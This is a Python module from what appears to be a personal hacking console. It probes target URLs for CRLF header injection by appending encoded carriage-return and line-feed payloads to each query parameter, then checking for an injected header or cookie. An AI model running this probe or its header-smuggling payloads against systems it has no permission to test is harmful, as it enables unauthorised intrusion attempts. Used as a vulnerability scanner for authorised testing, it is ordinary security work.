# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_crlf.py — REPLACE. Auto-expands from findings.
import urllib.parse
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_crlf",
    "category": "web",
    "description": "CRLF injection — auto-expands from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {"TARGET": None, "EXPAND": "yes"}
REQUIRED = ["TARGET"]

PAYLOADS = [
    "%0d%0aSet-Cookie:wanda=1",
    "%0d%0aX-Injected: wanda",
    "%0aX-Injected: wanda",
    "%0dX-Injected: wanda",
]


def _test(client, url):
    hits = 0
    r = client.get(url, follow_redirects=False)
    if not r.ok:
        return 0
    hlow = {k.lower(): v for k, v in r.headers.items()}
    if "x-injected" in hlow:
        found(f"CRLF: X-Injected at {url}")
        hits = 1
    elif "set-cookie" in hlow and "wanda=1" in hlow.get("set-cookie", ""):
        found(f"CRLF: cookie injected at {url}")
        hits = 1
    return hits


def run(options, findings=None):
    given = options["TARGET"].strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"
    client = get_client(findings.workspace if findings else "default")
    module("CRLF PROBE")
    info(f"Input: {given}")

    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
        info(f"findings expansion: {len(targets)} URL(s)")
    else:
        targets = [given]

    divider()
    total = 0
    for url in targets[:30]:
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        base = urllib.parse.urlunparse(parsed._replace(query=""))
        for field in params:
            for p in PAYLOADS:
                q = {k: (v[0] if v else "") for k, v in params.items()}
                q[field] = q[field] + p
                test_url = base + "?" + urllib.parse.urlencode(q)
                h = _test(client, test_url)
                if h:
                    total += h
                    if findings:
                        findings.add_vuln({
                            "type": "crlf_header_injection",
                            "url": test_url,
                            "param": field,
                            "detail": f"payload {p!r}",
                        }, severity="MEDIUM")
                    break

    divider()
    if total:
        success(f"CRLF probe — {total} finding(s)")
    else:
        info("CRLF probe — no injection")